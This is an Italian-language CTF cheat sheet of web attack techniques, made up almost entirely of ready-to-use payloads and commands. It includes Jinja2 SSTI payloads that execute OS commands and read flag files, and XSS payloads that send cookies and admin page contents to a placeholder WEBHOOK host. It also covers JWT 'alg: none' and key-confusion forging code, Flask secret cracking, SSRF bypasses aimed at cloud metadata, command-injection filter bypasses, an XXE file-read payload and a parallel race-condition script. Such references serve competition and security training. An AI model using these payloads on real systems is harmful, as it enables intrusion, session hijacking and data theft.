---
tags:
  - web-security
  - jwt
  - cookies
  - ssti
  - ssrf
  - xss
  - idor
  - enumeration
  - graphql
  - xxe
  - prototype-pollution
---

# 🌐 Web – Auth, Cookie/JWT, SSTI, OWASP & API Moderne

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Quando analizzi un'app web moderna (**Flask, FastAPI, Node/Express**), devi fare **directory/vhost discovery**, ispezionare **Cookie o JWT**, o verificare **SSTI, XSS, CSRF, SSRF, IDOR, Command Injection, Logic Flaws / Race Condition, GraphQL, XXE e Prototype Pollution**.

**Mappa rapida:** [[#1. Web Enumeration & Discovery (Black-Box)]] · [[#2. Cookie, Sessioni Flask & JWT]] · [[#3. SSTI (Server-Side Template Injection)]] · [[#4. XSS, CSRF, IDOR, SSRF & Command Injection]] · [[#5. Logic Flaws & Race Condition (TOCTOU)]] · [[#6. API Moderne: GraphQL, XXE & Prototype Pollution]]

| Cosa vedi nell'app / nel sorgente | Salta subito a |
| :--- | :--- |
| **App black-box / pagine nascoste / sottodomini / `/.git/`** | [[#1. Web Enumeration & Discovery (Black-Box)]] |
| **Cookie (`session=...`), Flask, header `Authorization: Bearer` (JWT)** | [[#2. Cookie, Sessioni Flask & JWT]] |
| **Testo utente riflesso in pagina / `render_template_string` / `{{ }}`** | [[#3. SSTI (Server-Side Template Injection)]] |
| **Bot admin, campo URL (`fetch`/`requests`), ID numerici `/api/10`, ping/shell** | [[#4. XSS, CSRF, IDOR, SSRF & Command Injection]] |
| **Saldo/coupon/voti, reset password (`Host`), SPA admin, parametri duplicati** | [[#5. Logic Flaws & Race Condition (TOCTOU)]] |
| **Endpoint `/graphql`, input XML, merge oggetti JSON su Node.js** | [[#6. API Moderne: GraphQL, XXE & Prototype Pollution]] |

---

## 1. Web Enumeration & Discovery (Black-Box)

Controlla sempre per primi:
- `/robots.txt`
- `/sitemap.xml`
- `/.git/` (se esposta, scaricala con `git_dumper.py http://target/.git/ ./dump_git` e analizzala con [[FORENSICS_File_Disk_Stego_e_Git]])
- Commenti HTML, file JS serviti al client, header di risposta (`curl -I http://target/`).

### Directory & Virtual Host Fuzzing (`gobuster`, `wfuzz`, `feroxbuster`)
```bash
# Ricerca directory e file (es. con estensione .php) escludendo risposte di dimensione fissa (soft-404)
gobuster dir -u http://target/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php --exclude-length 0
gobuster dir -u http://target/ --proxy http://127.0.0.1:8080 -w /usr/share/seclists/Discovery/Web-Content/common.txt --exclude-length 4829

# Ricorsivo con feroxbuster
feroxbuster -u http://target/subpath -w /usr/share/seclists/Discovery/Web-Content/common.txt

# Scoperta Virtual Host (sottodomini sullo stesso IP)
gobuster vhost -u http://target.lab/ -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -k
wfuzz -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u https://192.168.14.27 -H "HOST: FUZZ.target.lab" --hh 1950
```

---

## 2. Cookie, Sessioni Flask & JWT

### Triage rapido
1. Apri DevTools (`F12`) → **Application / Storage → Cookies** (oppure `curl -i` per vedere `Set-Cookie`).
2. Passa il cookie in **CyberChef** (*Magic*, *From Base64*, *URL Decode*, *JWT Decode*) per capire se contiene JSON, parametri modificabili (`role=user`) o `pickle`.
3. Ricorda: **firmato ≠ cifrato!** Sia i cookie Flask sia i JWT standard sono leggibili in chiaro dal client.

### Flask Session Cookie (`eyJ... . timestamp . signature`)
```bash
# Decodifica senza conoscere la SECRET_KEY
flask-unsign --decode --cookie "<COOKIE>"

# Crack della SECRET_KEY con wordlist
flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie "<COOKIE>"

# Forgia un nuovo cookie amministratore una volta nota la SECRET_KEY
flask-unsign --sign --cookie "{'user': 'admin'}" --secret "<SECRET_KEY>"
```

### JSON Web Token (`header.payload.signature`)
```bash
# Decodifica rapida del payload (secondo segmento) da terminale
echo "<PAYLOAD_BASE64URL>" | tr '_-' '/+' | base64 -d 2>/dev/null
```
**Vettori principali su JWT:**
- **`alg: none`:** imposta `"alg": "none"` nell'header e rimuovi la firma lasciando il punto finale (`header.payload.`).
- **Bruteforce segreto `HS256`:**
  ```bash
  hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
  john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt
  ```
- **Key Confusion (`RS256` → `HS256`):** se il server espone la chiave pubblica (`/jwks.json`, `/public.pem`) e non vincola `algorithms=["RS256"]`, prova a firmare con `HS256` usando la chiave pubblica RSA come segreto HMAC.
- **`kid` Injection:** testa Path Traversal (`"kid": "../../dev/null"` firmando con chiave vuota) o SQLi nell'header `kid`.
- **Audit sorgente:** cerca `verify_signature: False`, `SECRET_KEY` hardcoded o assenza di `algorithms=[...]` in `jwt.decode()`.

```python
# Forging rapido JWT in Python (alg: none oppure HS256 / Key Confusion)
import base64, json, jwt

def b64u(obj: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()

# 1) alg: none (senza firma, lascia il punto finale)
token_none = f"{b64u({'alg': 'none', 'typ': 'JWT'})}.{b64u({'user': 'admin'})}."

# 2) HS256 con segreto noto o chiave pubblica RSA (Key Confusion)
# key = open("public.pem").read()
# token_hs = jwt.encode({"user": "admin"}, key, algorithm="HS256")
```

---

## 3. SSTI (Server-Side Template Injection)

### Identificazione rapida
Invia il polyglot `{{7*7}}` `${7*7}` `<%= 7*7 %>` `#{7*7}`:
- Se `{{7*'7'}}` stampa **`7777777`** → **Jinja2** (Python/Flask).
- Se `{{7*'7'}}` stampa **`49`** → **Twig** (PHP).

### Payload Jinja2 (Flask)
```python
# Prima prova: spesso SECRET_KEY o FLAG sono già in config!
{{ config }}
{{ config.items() }}

# Lettura file / esecuzione comandi
{{ cycler.__init__.__globals__.os.popen('cat /flag*').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}
```
*(Se filtra parole o caratteri: `.` → `['__globals__']` o `|attr('__globals__')`; `_` → passa la stringa via query param `?a=__globals__` usando `request.args.a`; `{{ }}` → `{% print(...) %}`).*

**Segnale nel codice:** `render_template_string(f"Ciao {name}")` invece di `render_template_string("Ciao {{ name }}", name=name)`.

---

## 4. XSS, CSRF, IDOR, SSRF & Command Injection

### XSS (Cross-Site Scripting — spesso con bot admin)
- Payload base:
  ```html
  <script>fetch('https://WEBHOOK/?c='+encodeURIComponent(document.cookie))</script>
  ```
- Senza tag `<script>`: `<img src=x onerror="fetch('...')">`, `<svg onload="...">`.
- **Se `<` e `>` sono filtrati** ma sei dentro un attributo HTML (`src="..."` o `href="..."`):
  - Immagine: `x" onerror="document.forms[0].submit()`
  - Link `<a>` (senza bisogno di click!): `" autofocus="true" onfocus="fetch('...')" `
- Se `HttpOnly` protegge il cookie, fai leggere una pagina riservata dal bot:
  ```html
  <script>fetch('/admin').then(r=>r.text()).then(t=>fetch('https://WEBHOOK',{method:'POST',body:t}))</script>
  ```
- **Segnali nel codice:** `|safe`, `Markup(...)`, `dangerouslySetInnerHTML`, `v-html`, `innerHTML`.

### CSRF & CORS
- **Segnali:** endpoint `POST`/`PUT`/`DELETE` (o `GET` con side-effect) autenticati con cookie senza CSRF token né `SameSite=Lax/Strict`.
- **CORS errato:** `Access-Control-Allow-Origin: *` con `Allow-Credentials: true` o riflessione cieca di `Origin`.

### IDOR / BOLA
- **Segnali:** endpoint `/api/orders/1042` o parametri `user_id=` che interrogano il DB per solo ID senza verificare `owner_id == current_user.id`.

### SSRF (Server-Side Request Forgery)
- **Segnali:** `requests.get(url)`, `fetch(url)`, `curl_exec` su URL forniti dal client.
- **Target interni da testare:**
  - `http://127.0.0.1:PORT/`, `http://localhost/`, `http://[::1]/`, `http://0.0.0.0/`
  - Metadata cloud: `http://169.254.169.254/latest/meta-data/`
  - Schemi alternativi: `file:///etc/passwd`, `gopher://`
- **Bypass blacklist IP:** `127.1`, `2130706433` (decimale), `0x7f000001`, dominio che risolve a `127.0.0.1` (`localtest.me`), oppure redirect HTTP `302` da un tuo endpoint verso `http://127.0.0.1/`.

### OS Command Injection & Shell Filter Bypass
- **Separatori:** `; id`, `| id`, `|| id`, `&& id`, `` `id` ``, `$(id)`, newline `%0a`.
- **Bypass spazi:** `${IFS}` (`cat${IFS}/flag.txt`), `<` (`cat</flag.txt`).
- **Bypass blacklist (`flag`, `cat`):** `c'a't /fl''ag*`, `tac`, `head`, `tail`, `base64 /fl?g.txt`.
- **Bypass blacklist severa con globbing (`?` / `*`):** se quasi tutte le lettere sono bloccate (es. hai solo `/?*` + poche lettere), usa wildcard per raggiungere binari e file: `/?s?/???/l?ss ?l??` (`/usr/bin/less flag`) o `/bin/c?t ?l??`.

---

## 5. Logic Flaws & Race Condition (TOCTOU)

- **Manipolazione workflow / prezzi / cookie oracle:** verifica se puoi saltare step intermedi, modificare `is_admin` / timestamp nei cookie non firmati, o osservare la **lunghezza del cookie** restituito (se cambia quando indovini una scelta, fa da oracolo!).
- **`Host` Header Poisoning:** su reset password / magic-link email, prova a cambiare l'header `Host: tuo-webhook.tld` (se Nginx/backend usa `$_SERVER['HTTP_HOST']`, il link con il token admin arriverà a te).
- **HTTP Parameter Pollution (HPP):** su URL generati e firmati da parametri utente, invia `id=1%26id%3D6` (`1&id=6`): controlli come `intval()` vedono `1`, mentre `$_GET['id']` su PHP prende l'**ultimo** valore (`6`).
- **SPA / Client-side Auth Check:** se il frontend nasconde una tab admin (`if (res.is_admin)`), chiama direttamente gli endpoint API `/api/admin` dal terminale — spesso il server non verifica i permessi.
- **Race Condition (Check-Then-Act & `express-session`):** quando il server fa `SELECT balance` → `if balance >= price` → `UPDATE balance` senza transazioni atomiche, oppure su Node `express-session` con `resave: true` (una `GET /` parallela a `POST /buy` sovrascrive la sessione ripristinando il saldo vecchio!), invia richieste parallele:

```python
from concurrent.futures import ThreadPoolExecutor
import requests

with requests.Session() as s:
    # s.post("http://target/login", data={...})  # se serve sessione autenticata
    def hit(_):
        return s.post("http://target/redeem", json={"code": "GIFT50"}, timeout=10).text

    with ThreadPoolExecutor(max_workers=20) as ex:
        print(list(ex.map(hit, range(20))))
```

---

## 6. API Moderne: GraphQL, XXE & Prototype Pollution

- **GraphQL (`/graphql`):** se attivo, testa una query di **Introspection** per scoprire tutte le query, mutation e campi nascosti:
  ```graphql
  { __schema { types { name fields { name } } } }
  ```
- **XXE (XML External Entity):** se un endpoint accetta XML, verifica se risolve entità esterne (`file:///etc/passwd` o `php://filter/...`):
  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
  <root>&xxe;</root>
  ```
- **Prototype Pollution (Node.js / Express):** in oggetti JSON/merge ricorsivi non validati, testa chiavi `"__proto__"` o `"constructor": {"prototype": {"isAdmin": true}}` per inquinare proprietà di default.
